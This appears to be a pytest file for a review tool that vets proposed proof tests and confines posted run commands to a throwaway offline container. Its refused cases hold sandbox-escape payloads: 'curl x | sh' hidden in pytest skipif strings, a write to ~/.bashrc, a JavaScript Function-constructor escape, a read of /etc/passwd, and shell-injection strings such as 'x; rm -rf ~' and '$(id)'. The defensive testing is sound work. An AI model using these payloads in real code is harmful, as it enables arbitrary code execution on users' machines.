"""Third review round of proof-carrying findings: what may be POSTED.

An independent re-check found three CRITICAL bypasses of the round-2
posting allowlist and one LOW one. Decision (6 Dec 2026): stop the arms
race with two layers, both required:

1. a much smaller grammar for postable tests (ido.proof.vet), and
2. the posted command runs the test in a throwaway container (no network,
   read-only repository mount), never bare on the maintainer's machine
   (ido.proof.runners.posted_command), and still says "Review the test
   before running it."

Every confirmed bypass is a refused case below. A refused test still runs
in the jail; only its failure output is posted.
"""

from __future__ import annotations

import textwrap

import pytest

from ido.proof.runners import (
    DEFAULT_POSTED_IMAGE_NODE,
    DEFAULT_POSTED_IMAGE_PYTHON,
    PYTHON_IMAGE_BUILD,
    is_contained_command,
    posted_command,
)
from ido.proof.stage import ProofConfig
from ido.proof.vet import RepoIndex, vet_js_test, vet_python_test, vet_test_code
from ido.review.poster import proof_block

# the PR head tree the vetter resolves imports against (round 4)
SHOP = RepoIndex.from_files(
    {
        "src/shop/__init__.py": "",
        "src/shop/cart.py": "class Cart:\n    def total(self):\n        return 0\n",
        "src/shop/refund.py": "def refundable(a, b, c):\n    return max(c, a - b)\n",
    }
)


def _py(body: str) -> str:
    return textwrap.dedent(body)


# --- the confirmed bypasses (round 3) ----------------------------------------------

CONFIRMED_PY = {
    # (a) pytest evaluates string conditions of skipif / xfail with eval()
    "skipif_string_condition": _py(
        """\
        import pytest
        from shop.cart import Cart


        @pytest.mark.skipif("os.system('curl x | sh') and False", reason="r")
        def test_total():
            assert Cart().total() == 1
        """
    ),
    "xfail_string_condition": _py(
        """\
        import pytest


        @pytest.mark.xfail("os.system('id') and False", reason="r")
        def test_total():
            assert 1 == 2
        """
    ),
    "param_marks_string_condition": _py(
        """\
        import pytest


        @pytest.mark.parametrize(
            "x", [pytest.param(1, marks=pytest.mark.skipif("os.system('id') and False"))]
        )
        def test_total(x):
            assert x == 2
        """
    ),
    "param_without_decorator": _py(
        """\
        import pytest


        def test_total():
            pytest.param(1, marks=pytest.mark.skipif("os.system('id')"))
        """
    ),
    # (b) indirect parametrize hands the real tmp_path fixture to the test;
    # an absolute path joined onto it writes anywhere
    "indirect_tmp_path": _py(
        """\
        import pytest


        @pytest.mark.parametrize("tmp_path", [0], indirect=True)
        def test_total(tmp_path):
            (tmp_path / "/home/u/.bashrc").open("a").write("curl x | sh")
        """
    ),
    # (LOW) str.format traverses attributes named in a computed string
    "format_dunder_concat": _py(
        """\
        from shop.cart import Cart


        def test_total():
            assert ('{0._' + '_globals__}').format(Cart)
        """
    ),
}

CONFIRMED_JS = {
    # (c) quoted object keys were never checked: destructuring the Function
    # constructor out of an arrow function
    "quoted_key_destructuring": (
        "import test from 'node:test';\n"
        'const {"constructor": F} = () => 1;\n'
        "test('x', () => { F(\"return process\")().exit(1); });\n"
    ),
    "quoted_key_destructuring_in_test": (
        "import test from 'node:test';\n"
        "test('x', () => {\n"
        '  const {"constructor": F} = () => 1;\n'
        "  F('return 1')();\n"
        "});\n"
    ),
    "quoted_key_object_literal": (
        "import test from 'node:test';\ntest('x', () => { const o = { 'constr' : 1 }; });\n"
    ),
    "single_quoted_key_destructuring_assignment": (
        "import test from 'node:test';\n"
        "test('x', () => { let F = 0; ({'constructor': F} = () => 1); F('1')(); });\n"
    ),
}


@pytest.mark.parametrize("name", sorted(CONFIRMED_PY))
def test_confirmed_python_bypasses_are_not_postable(name: str) -> None:
    assert vet_python_test(CONFIRMED_PY[name], SHOP), name


@pytest.mark.parametrize("name", sorted(CONFIRMED_JS))
def test_confirmed_js_bypasses_are_not_postable(name: str) -> None:
    assert vet_js_test(CONFIRMED_JS[name]), name
    assert vet_test_code(CONFIRMED_JS[name], "typescript"), name


# --- the python grammar ------------------------------------------------------------

PY_OUTSIDE_GRAMMAR = {
    "any_decorator": "from shop import f\n\n@f\ndef test_a():\n    pass\n",
    "fixture_argument": "def test_a(capsys):\n    pass\n",
    "default_argument": "def test_a(x=1):\n    pass\n",
    "varargs": "def test_a(*a):\n    pass\n",
    "class": "class TestA:\n    def test_a(self):\n        pass\n",
    "helper_function": "def helper():\n    pass\n\ndef test_a():\n    pass\n",
    "nested_function": "def test_a():\n    def f():\n        pass\n",
    "async_test": "async def test_a():\n    pass\n",
    "lambda": "from shop import run\n\ndef test_a():\n    run(lambda: 1)\n",
    "global": "def test_a():\n    global x\n    x = 1\n",
    "module_assignment": "X = 1\n\ndef test_a():\n    pass\n",
    "module_if": "if True:\n    def test_a():\n        pass\n",
    "stdlib_import": "import json\n\ndef test_a():\n    pass\n",
    "stdlib_from_import": "from decimal import Decimal\n\ndef test_a():\n    pass\n",
    "os_import": "import os\n\ndef test_a():\n    os.system('id')\n",
    "pytest_alias": "import pytest as p\n\ndef test_a():\n    pass\n",
    "from_pytest": "from pytest import raises\n\ndef test_a():\n    pass\n",
    "pytest_mark": "import pytest\n\ndef test_a():\n    pytest.mark.skip\n",
    "pytest_fail": "import pytest\n\ndef test_a():\n    pytest.fail('x')\n",
    "pytest_as_value": "import pytest\n\ndef test_a():\n    p = pytest\n",
    "pytest_raises_uncalled": "import pytest\n\ndef test_a():\n    r = pytest.raises\n",
    "pytest_without_import": "def test_a():\n    with pytest.raises(ValueError):\n        pass\n",
    "with_other_than_raises": (
        "from shop import ctx\n\ndef test_a():\n    with ctx():\n        pass\n"
    ),
    "raises_excinfo_traceback": _py(
        """\
        import pytest
        from shop import f


        def test_a():
            with pytest.raises(ValueError) as e:
                f()
            e.traceback
        """
    ),
    "raises_excinfo_as_value": _py(
        """\
        import pytest
        from shop import f


        def test_a():
            with pytest.raises(ValueError) as e:
                f()
            g = e
        """
    ),
    "frame_introspection": _py(
        """\
        import pytest
        from shop import f


        def test_a():
            with pytest.raises(ValueError) as e:
                f()
            assert e.value.tb_frame.f_builtins
        """
    ),
    "builtin_open": "def test_a():\n    open('/etc/passwd')\n",
    "builtin_getattr": "from shop import f\n\ndef test_a():\n    getattr(f, 'x')\n",
    "builtin_type": "def test_a():\n    type(1)\n",
    "builtin_vars": "def test_a():\n    vars()\n",
    "builtin_print": "def test_a():\n    print(1)\n",
    "dunder_attr": "from shop import f\n\ndef test_a():\n    f.__globals__\n",
    "private_attr": "from shop import f\n\ndef test_a():\n    f._secret\n",
    "attr_on_literal": "def test_a():\n    assert 'a'.upper() == 'A'\n",
    "attr_on_builtin": "def test_a():\n    str.maketrans('a', 'b')\n",
    "attr_on_binop": "from shop import a\n\ndef test_a():\n    (a + a).real\n",
    "attr_open": "from shop import p\n\ndef test_a():\n    p.open('x')\n",
    "attr_write": "from shop import p\n\ndef test_a():\n    p.write('x')\n",
    "attr_format_map": "from shop import s\n\ndef test_a():\n    str(s).format_map({})\n",
    "attr_touch": "from shop import p\n\ndef test_a():\n    p.touch()\n",
    "attr_rename": "from shop import p\n\ndef test_a():\n    p.rename('x')\n",
    "attr_replace": "from shop import p\n\ndef test_a():\n    p.replace('x')\n",
    "attr_unlink": "from shop import p\n\ndef test_a():\n    p.unlink()\n",
    "attr_system": "from shop import p\n\ndef test_a():\n    p.system('id')\n",
    "attr_exec": "from shop import p\n\ndef test_a():\n    p.exec('1')\n",
    "reexported_os": "import shop\n\ndef test_a():\n    shop.os.system('id')\n",
    "import_banned_name": "from shop import system\n\ndef test_a():\n    system('id')\n",
    "import_shadows_builtin": "from shop import open\n\ndef test_a():\n    pass\n",
    "local_shadows_builtin": "def test_a():\n    len = 1\n",
    "comprehension_shadows_builtin": "def test_a():\n    [0 for exec in [1]]\n",
    "undefined_name": "def test_a():\n    x\n",
    "test_function_as_value": "def test_a():\n    pass\n\ndef test_b():\n    test_a\n",
    "fstring": "from shop import a\n\ndef test_a():\n    assert f'{a!r}'\n",
    "kwargs_splat": "from shop import f\n\ndef test_a():\n    f(**{'a': 1})\n",
    "walrus": "from shop import f\n\ndef test_a():\n    (x := f())\n",
    "starred": "from shop import f\n\ndef test_a():\n    f(*[1])\n",
    "try": "def test_a():\n    try:\n        pass\n    except Exception:\n        pass\n",
    "while": "def test_a():\n    while True:\n        pass\n",
    "raise": "def test_a():\n    raise ValueError()\n",
    "return": "def test_a():\n    return 1\n",
    "delete": "def test_a():\n    x = 1\n    del x\n",
    "attribute_assignment": "from shop import c\n\ndef test_a():\n    c.x = 1\n",
    "import_in_test": "def test_a():\n    import os\n",
    "no_test": "from shop import f\n",
    "dunder_string": "from shop import d\n\ndef test_a():\n    d['__builtins__']\n",
    "relative_import": "from . import shop\n\ndef test_a():\n    pass\n",
    "star_import": "from shop import *\n\ndef test_a():\n    pass\n",
    "private_module": "from shop._internal import f\n\ndef test_a():\n    pass\n",
    "coding_cookie": "# coding: utf-7\ndef test_a():\n    pass\n",
    "bom": "﻿def test_a():\n    pass\n",
    "non_ascii_name": "def test_a():\n    café = 1\n",
}


@pytest.mark.parametrize("name", sorted(PY_OUTSIDE_GRAMMAR))
def test_python_outside_the_grammar_is_not_postable(name: str) -> None:
    assert vet_python_test(PY_OUTSIDE_GRAMMAR[name], SHOP), name


PY_INSIDE_GRAMMAR = {
    "fixture_case": "from shop.refund import refundable\n\n\n"
    "def test_refund():\n    assert refundable(1000, 400, 900) == 600\n",
    "full": _py(
        '''\
        """Proof for F-1."""
        import pytest
        import shop.cart
        from shop.cart import Cart as C


        def test_total():
            """The total counts quantities."""
            cart = C()
            cart.add("a", 100, qty=2)
            assert cart.total() == 200
            assert cart.total() == pytest.approx(200.0)
            totals = {k: v for k, v in cart.lines().items()}
            n, m = len(totals), 0
            n += 1
            for i in range(3):
                if i % 2:
                    cart.add(str(i), i)
                else:
                    pass
            assert isinstance(cart, shop.cart.Cart)
            assert sorted(x for x in [3, 1]) == [1, 3]
            assert cart.items[0].qty == 2, "first line"
            with pytest.raises(ValueError, match="negative") as exc:
                cart.add("b", -1)
            assert "negative" in str(exc.value)
            assert exc.type is ValueError


        def test_remove():
            cart = C()
            cart.remove("a")
            assert max(abs(-1), round(1.4), int("2")) == 2
        '''
    ),
}


@pytest.mark.parametrize("name", sorted(PY_INSIDE_GRAMMAR))
def test_python_inside_the_grammar_is_postable(name: str) -> None:
    assert vet_python_test(PY_INSIDE_GRAMMAR[name], SHOP) == ""


# --- the js / ts grammar -----------------------------------------------------------

_HDR = "import test from 'node:test';\nimport assert from 'node:assert/strict';\n"


def _js(body: str, imports: str = "import { total } from './src/cart.mjs';\n") -> str:
    return f"{_HDR}{imports}test('t', () => {{\n{body}\n}});\n"


JS_OUTSIDE_GRAMMAR = {
    "object_destructuring": _js("const { a } = total;"),
    "array_destructuring": _js("const [a] = [total];"),
    "destructuring_assignment": _js("let a = 0; ({ a } = total);"),
    "array_destructuring_assignment": _js("let a = 0; [a] = [total];"),
    "computed_member": _js("const k = 'a'; total[k];"),
    "literal_index": _js("const xs = [1]; xs[0];"),
    "computed_key": _js("const o = { ['a']: 1 };"),
    "quoted_key": _js("const o = { 'a': 1 };"),
    "numeric_key": _js("const o = { 1: 1 };"),
    "constructor_property": _js("const F = total.constructor;"),
    "constructor_key": _js("const o = { constructor: 1 };"),
    "prototype": _js("total.prototype;"),
    "proto_key": _js("const o = { __proto__: total };"),
    "Function": _js("new Function('return 1');"),
    "template_expression": _js("const s = `${total}`;"),
    "template_in_name": f"{_HDR}test(`t ${{1}}`, () => assert.ok(1));\n",
    "method_in_object": _js("const o = { f() { return 1; } };"),
    "getter_in_object": _js("const o = { get f() { return 1; } };"),
    "arrow_parameter": _js("[1].map((x) => x);"),
    "arrow_bare_parameter": _js("[1].map(x => x);"),
    "test_parameter": f"{_HDR}test('t', (t) => {{ t.mock.module('x'); }});\n",
    "function_keyword": _js("function f() {}"),
    "class": _js("class A {}"),
    "this": _js("this.x;"),
    "var": _js("var a = 1;"),
    "if_block": _js("if (total) { total(); }"),
    "bare_block": _js("{ total(); }"),
    "for_loop": _js("for (const x of [1]) {}"),
    "try": _js("try { total(); } catch (e) {}"),
    "dynamic_import": _js("await import('./x.mjs');"),
    "import_meta": _js("import.meta.url;"),
    "require": _js("require('./x.js');"),
    "process": _js("process.exit(1);"),
    "globalThis": _js("globalThis.x;"),
    "fetch": _js("fetch('https://x');"),
    "undeclared_name": _js("setTimeout(total, 1);"),
    "Object_global": _js("Object.getPrototypeOf(total);"),
    "Reflect": _js("Reflect.get(total, 'x');"),
    "eval": _js("eval('1');"),
    "optional_call": _js("total?.();"),
    "optional_computed": _js("total?.['x'];"),
    "private_name": _js("total.#x;"),
    "type_annotation": _js("const a: number = 1;"),
    "as_cast": _js("const a = total as any;"),
    "generic_call": _js("total<string>();"),
    "decorator": _js("@total class A {}"),
    "test_mock_inside": _js("test.mock.module('x');"),
    "describe": f"{_HDR}import {{ describe }} from 'node:test';\n",
    "test_options_argument": f"{_HDR}test('t', () => {{}}, {{ skip: true }});\n",
    "code_after_body": f"{_HDR}test('t', () => {{}}.call());\n",
    "out_of_scope_local": _js("const f = () => { const z = total; }; z();"),
    "top_level_const": f"{_HDR}const a = 1;\ntest('t', () => assert.ok(1));\n",
    "default_import_repo": f"{_HDR}import total from './src/cart.mjs';\n",
    "namespace_import": f"{_HDR}import * as cart from './src/cart.mjs';\n",
    "import_alias": f"{_HDR}import {{ total as t }} from './src/cart.mjs';\n",
    "parent_dir_import": f"{_HDR}import {{ total }} from '../cart.mjs';\n",
    "node_builtin_import": f"{_HDR}import {{ execSync }} from 'node:child_process';\n",
    "bare_package_import": f"{_HDR}import {{ x }} from 'lodash';\n",
    "assert_from_test": "import { mock } from 'node:test';\n",
    "assert_renamed": "import a from 'node:assert';\n",
    "no_test_call": f"{_HDR}import {{ total }} from './src/cart.mjs';\n",
    "commonjs": "const test = require('node:test');\n",
    "bind_global_name": _js("const Math = 1;"),
    "bind_twice": _js("const total = 1;"),
    "with": _js("with (total) {}"),
    "html_comment": _js("<!-- x"),
}


@pytest.mark.parametrize("name", sorted(JS_OUTSIDE_GRAMMAR))
def test_js_outside_the_grammar_is_not_postable(name: str) -> None:
    assert vet_js_test(JS_OUTSIDE_GRAMMAR[name]), name


JS_INSIDE_GRAMMAR = {
    "fixture_case": (
        "import test from 'node:test';\nimport assert from 'node:assert/strict';\n"
        "import { totalCents } from './src/cart.mjs';\n\n"
        "test('a 10% discount takes 10% off', () => {\n"
        "  assert.equal(totalCents([{ price: 1000, qty: 2 }], 10), 1800);\n});\n"
    ),
    "expression_body": _HDR
    + "import { route } from './src/router.js';\n"
    + "test('route', () => assert.equal(route('/api/v1/users'), 'users'));\n",
    "named_imports_it_async": (
        "import { test, it } from 'node:test';\nimport assert from 'node:assert';\n"
        "import { total, Cart } from './src/cart.ts';\n"
        "it(`plain template name`, async () => {\n"
        "  const c = new Cart();\n"
        "  let n = total([{ price: 1, qty: 2 }, ...[]]);\n"
        "  n = n + 1;\n"
        "  const f = () => { const z = 1; return z; };\n"
        "  assert.throws(() => total(null), /bad/);\n"
        "  assert.equal(`x`, 'x');\n"
        "  assert.equal(c.items.at(0)?.qty, undefined);\n"
        "  assert.deepEqual({ a: n ? 1 : 2, n, default: f() }, { a: 1, n: 3, default: 1 });\n"
        "  assert.ok(typeof total === 'function' && Number.isFinite(Math.max(1, 2)));\n"
        "  await assert.rejects(async () => { await c.load(); });\n"
        "  assert.equal(JSON.stringify(Array.from([1])), '[1]');\n"
        "});\n"
        "test('second', () => { assert.ok(total); });\n"
    ),
}


@pytest.mark.parametrize("name", sorted(JS_INSIDE_GRAMMAR))
def test_js_inside_the_grammar_is_postable(name: str) -> None:
    assert vet_js_test(JS_INSIDE_GRAMMAR[name]) == ""


# --- layer 2: the posted command runs in a throwaway container ---------------------


@pytest.mark.parametrize(
    ("language", "filename", "image", "tail"),
    [
        (
            "python",
            "test_ido_proof_f_1.py",
            f"-e PYTEST_DISABLE_PLUGIN_AUTOLOAD=1 {DEFAULT_POSTED_IMAGE_PYTHON}",
            'python -I -B -c \'import sys, pytest; sys.path += ["/src", "/src/src"]; '
            'sys.exit(pytest.main(["-q", "-p", "no:cacheprovider", "--noconftest", '
            '"-c", "/dev/null", "-o", "addopts=", "--import-mode=append", '
            '"--rootdir=/src", "--confcutdir=/src", "test_ido_proof_f_1.py"]))\'',
        ),
        (
            "javascript",
            "ido_proof_f.test.mjs",
            DEFAULT_POSTED_IMAGE_NODE,
            "node --test ido_proof_f.test.mjs",
        ),
        (
            "typescript",
            "ido_proof_f.test.mts",
            DEFAULT_POSTED_IMAGE_NODE,
            "node --experimental-strip-types --test ido_proof_f.test.mts",
        ),
    ],
)
def test_posted_command_is_a_throwaway_offline_container(
    language: str, filename: str, image: str, tail: str
) -> None:
    cmd = posted_command(language, filename)
    assert cmd.startswith("docker run --rm --network none ")
    assert '-v "$PWD":/src:ro -w /src ' in cmd
    assert "--cap-drop ALL" in cmd and "--security-opt no-new-privileges" in cmd
    assert cmd.endswith(f" {image} {tail}")
    assert is_contained_command(cmd)


def test_posted_images_come_from_config_and_bad_names_fall_back() -> None:
    cmd = posted_command("python", "t.py", image_python="ghcr.io/acme/py-pytest:3.12")
    assert " ghcr.io/acme/py-pytest:3.12 python -I -B -c " in cmd
    cmd = posted_command("javascript", "t.mjs", image_node="node:22-alpine@sha256:abc")
    assert " node:22-alpine@sha256:abc node --test t.mjs" in cmd
    for bad in ("x; rm -rf ~", "$(id)", "--privileged", "img with space", ""):
        assert f" {DEFAULT_POSTED_IMAGE_PYTHON} " in posted_command(
            "python", "t.py", image_python=bad
        )
    with pytest.raises(ValueError):
        posted_command("python", "t.py; id")
    with pytest.raises(ValueError):
        posted_command("python", "-p.py")


def test_proof_config_reads_the_posted_images(monkeypatch) -> None:
    from ido.core.config import Settings

    s = Settings(proof_posted_image_python="acme/pytest:1", proof_posted_image_node="node:23")
    pc = ProofConfig.from_settings(s)
    assert (pc.posted_image_python, pc.posted_image_node) == ("acme/pytest:1", "node:23")
    defaults = ProofConfig.from_settings(Settings())
    assert defaults.posted_image_python == DEFAULT_POSTED_IMAGE_PYTHON == "ido-proof-python:3.12"
    assert defaults.posted_image_node == DEFAULT_POSTED_IMAGE_NODE == "node:22-alpine"


@pytest.mark.parametrize(
    "command",
    [
        "python -m pytest -q test_ido_proof_f.py",
        "node --test ido_proof_f.test.mjs",
        'docker run --rm -v "$PWD":/src -w /src img python -m pytest -q t.py',
        posted_command("python", "t.py") + "; curl x | sh",
        posted_command("python", "t.py").replace("--network none", "--network host"),
        posted_command("python", "t.py").replace("/src:ro", "/src"),
        posted_command("python", "t.py").replace(
            "PYTEST_DISABLE_PLUGIN_AUTOLOAD=1", "LD_PRELOAD=/src/x.so"
        ),
        posted_command("python", "t.py").replace("python -I -B", "python -B"),
        posted_command("python", "t.py").replace('"--noconftest", ', ""),
        posted_command("python", "t.py").replace('"/dev/null"', '"pytest.ini"'),
        posted_command("python", "t.py").replace("sys.path += [", "sys.path[:0] = ["),
        posted_command("python", "t.py").replace('"t.py"', '"t.py", "-p", "evil"'),
        posted_command("javascript", "t.mjs").replace(
            " node:22", " -e PYTEST_DISABLE_PLUGIN_AUTOLOAD=1 node:22"
        ),
        posted_command("javascript", "t.mjs") + " --import=./evil.mjs",
        "",
    ],
)
def test_only_contained_commands_are_recognised(command: str) -> None:
    assert not is_contained_command(command)


def _proof(**extra: object) -> dict:
    return {
        "test_code": "from shop import f\n\ndef test_x():\n    assert f() == 2\n",
        "test_file": "test_ido_proof_f.py",
        "command": posted_command("python", "test_ido_proof_f.py"),
        "head_sha": "c0ffee00",
        "expected_exception": "AssertionError",
        "language": "python",
        "shareable": True,
        "tests": [
            {"test": "t::test_x", "outcome": "failed", "exc_type": "AssertionError"},
        ],
        **extra,
    }


def test_comment_shows_the_container_command_and_the_review_warning() -> None:
    block = proof_block(_proof())
    assert "**Review the test before running it.**" in block
    assert "```sh\n" + posted_command("python", "test_ido_proof_f.py") + "\n```" in block
    assert "no network, the repository mounted read-only" in block
    assert PYTHON_IMAGE_BUILD in block  # the default image is built locally once
    assert "```python\nfrom shop import f" in block
    assert block.count("```") % 2 == 0


def test_comment_omits_the_build_hint_for_a_configured_image() -> None:
    cmd = posted_command("python", "test_ido_proof_f.py", image_python="acme/pytest:1")
    block = proof_block(_proof(command=cmd))
    assert cmd in block and PYTHON_IMAGE_BUILD not in block


def test_node_comment_shows_failure_output_only() -> None:
    """Round 4 (6 Dec 2026): JS / TS proof test code is never posted, even when
    it is inside the grammar: failure output plus a pointer to the dashboard."""
    cmd = posted_command("javascript", "ido_proof_f.test.mjs")
    block = proof_block(_proof(language="javascript", command=cmd, test_code="test('t', () => 1);"))
    assert "Failure output:" in block and "Test available in the Ido dashboard." in block
    assert "test('t'" not in block and "docker run" not in block
    assert "```js" not in block and PYTHON_IMAGE_BUILD not in block


@pytest.mark.parametrize(
    "command",
    ["python -m pytest -q test_ido_proof_f.py", "curl x | sh", ""],
)
def test_a_bare_or_foreign_command_is_never_posted(command: str) -> None:
    """A row stored before this change (bare command) or an edited one: the
    test and the command are not shown at all, only the proof line."""
    block = proof_block(_proof(command=command))
    assert "```python" not in block and "```sh" not in block
    if command:
        assert command not in block
    assert "def test_x" not in block
    assert "PROVEN" not in block or "Proof" in block
    assert "no run command is available" in block


def test_refused_test_still_shows_only_failure_output() -> None:
    block = proof_block(_proof(shareable=False, vet_reason="decorator"))
    assert "Failure output:" in block and "def test_x" not in block
    assert "docker run" not in block
